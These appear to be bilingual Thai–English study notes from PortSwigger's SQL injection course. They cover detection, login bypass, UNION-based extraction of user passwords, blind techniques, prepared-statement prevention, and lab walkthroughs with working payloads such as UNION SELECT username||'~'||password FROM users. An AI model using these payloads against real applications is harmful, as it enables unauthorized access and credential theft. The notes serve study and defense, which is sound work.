# SQL injection

## ที่มา
- [PortSwigger](https://portswigger.net) 

## Definition
- allow an attacker to interfere (view, modify, delete) with queries that application makes to database

## Detection
### submit
- ' 
- sql-specific syntax 
- boolean conditions : OR 1=1, OR 1=2
- payloads to trigger time delays
- OAST payloads to trigger out-of-band network interation
### and look for errors, anomalies, or differences in the responses

## syntax
### -- 
comment indicator (ข้างหลังถือเป็น comment)
ใช้จริงเติม '--
### 1=1
always true 
ใช้จริงเติม + เช่น +OR+1=1
### URL encode 
ก่อนส่ง ตั้งแต่ ' ถึง -- (Ctrl + U)
### string 
ต้องอยู่ใน ' '
### || 
ตัวเชื่อม string

## SQL injection examples
### Retrieving hidden data
#### case 1
สมมติ URL เป็น
https://insecure-website.com/products?category=Gifts
SQL query คือ
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
แต่ถ้า attacker เปลี่ยนเป็น 
https://insecure-website.com/products?category=Gifts'--
SQL query คือ
```sql
SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1
```
แสดงว่า released = 1 จะไม่มีผลอะไรกับ query
ถ้าเปลี่ยนเป็น
https://insecure-website.com/products?category=Gifts'+OR+1=1--
SQL query คือ
```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```
ทำให้แสดงทุกอย่าง ไม่จำเป็นต้องเป็น Gifts ก็ได้

### Subverting application logic
#### case 1
```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = '''bluecheese'
```
จากตอนแรกถ้า query ส่งกลับข้อมูลของ user นี้ จะ log in ได้ แต่ตอนนี้ไม่จำเป็นต้องมี password ที่ถูกต้อง แค่มี username นั้นอยู่จริงก็สามารถ log in ได้แล้ว

### Retrieving data from other database tables
#### case 1
```sql
SELECT name, description FROM products WHERE category = 'Gifts'
' UNION SELECT username, password FROM users--
```
ทำให้ return username กับ passwords ออกมารวมกับ names และ descriptions

### Blind SQL injection vulnerabilities
- ไม่ได้แสดง response ของการ query เหมือนอันอื่น 
- attacker ต้องเดาข้อมูลว่าเว็บเปลี่ยนไปหรือไม่ เพื่อรู้ว่าใช่หรือไม่ จาก
#### Boolean / Error-based
- ดูว่าใช่หรือไม่จากการ change logic of the query 
#### Time-based
- ดูว่าใช่หรือไม่จากเวลาที่ใช้ในการตอบ 
#### Out-of-band / OAST
- ให้ server ส่งข้อมูลมาหาเอง 
- สั่ง database ติดต่อไป server ที่ attacker เป็นเจ้าของ แล้วดู log ของ server ตัวเองจะเห็นข้อมูล

## Second-order SQL injection
### first-order
when app processes user input from HTTP request and incorporate it into SQL query in an unsafe way
### second-order
when app takes user input from HTTP request and stores it for future use (เก็บใน database) ยังไม่มี valnerability ไปมีตอน handle different HTTP request -> app เอา stored data มาใช้แล้วทำเหมือน first-order

## Examining the database
### SQL injection cheat sheet by PortSwigger
https://portswigger.net/web-security/sql-injection/cheat-sheet

## How to prevent SQL injection
#### case 1
```sql
String query = "SELECT * FROM products WHERE category = '"+ input + "'";
Statement statement = connection.createStatement();
ResultSet resultSet = statement.executeQuery(query);
```
ตอนแรก vulnerable เพราะต่อ string ตรง ๆ
```sql
PreparedStatement statement = connection.prepareStatement("SELECT * FROM products WHERE category = ?");
statement.setString(1, input);
ResultSet resultSet = statement.executeQuery();
```
อันนี้คือแบบที่แก้แล้ว เพราะแยกเป็น 2 ส่วน
- โครงของ query ที่มี ? เป็นช่องว่างไว้ -> database จะรู้ว่าคำสั่งมีหน้าตาแบบนี้
- ค่าที่ใส่ใน ? ส่งไปทีหลัง -> database จะมองเป็นข้อมูล ไม่ใช่คำสั่ง สมมติมี input เข้ามาว่า Gifts' OR 1=1-- แทนที่จะมองเป็นคำสั่ง ก็มองเป็นหมวดหมู่ที่กำลังหา และถ้าไม่มี match ก็ไม่ส่งอะไรกลับมา

## Querying the database type and version
| Database type | Query |
|------|-----------|
| Microsoft, MySQL | SELECT @@version |
| Oracle | SELECT * FROM v$version |

## Listing the contents of the database
```sql
SELECT * FROM information_schema.tables
```
ให้ข้อมูล table ทั้งหมด
```sql
SELECT * FROM information_schema.columns WHERE table_name = 'Users'
```
ให้ข้อมูล column ทั้งหมดในตารางชื่อ Users

# Labs
- [x] SQL injection in WHERE clause allowing retrieval of hidden data
- [x] SQL injection allowing login bypass
- [x] UNION attack, determining the number of columns
- [x] UNION attack, finding a column containing text
- [x] UNION attack, retrieving data from other tables
- [x] UNION attack, retrieving multiple values in a single column

# UNION attack
ต้องมีจำนวนคอลัมน์เท่ากัน และชนิดข้อมูลเข้ากันได้

## Lab 1: find number of column
**ORDER BY** ไล่เพิ่มเลขจน error
````
' ORDER BY 1--   -> 200
' ORDER BY 2--   -> 200
' ORDER BY 3--   -> 200
' ORDER BY 4--   -> 500
````
จำนวนคอลัมน์ = เลขสุดท้ายที่ยังเป็น 200

**UNION SELECT NULL** เพิ่ม NULL จนไม่ error
````
' UNION SELECT NULL,NULL,NULL--   -> 200 
````
ใช้ NULL เพราะใส่ได้ทุก data type

## Lab 2: find a column that accepts text (string)
แทน NULL ทีละช่องด้วย string ดูว่าช่องไหนไม่ error

## Lab 3: retrieve data from other tables
ดึงข้อมูลจริงจากตารางอื่นด้วย FROM
```
'+UNION+SELECT+username,password+FROM+users--
```

## Lab 4: retrieving multiple values in a single column
มีคอลัมน์รับ string ได้แค่ช่องเดียว แต่ต้องเก็บค่า username และ password
```
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

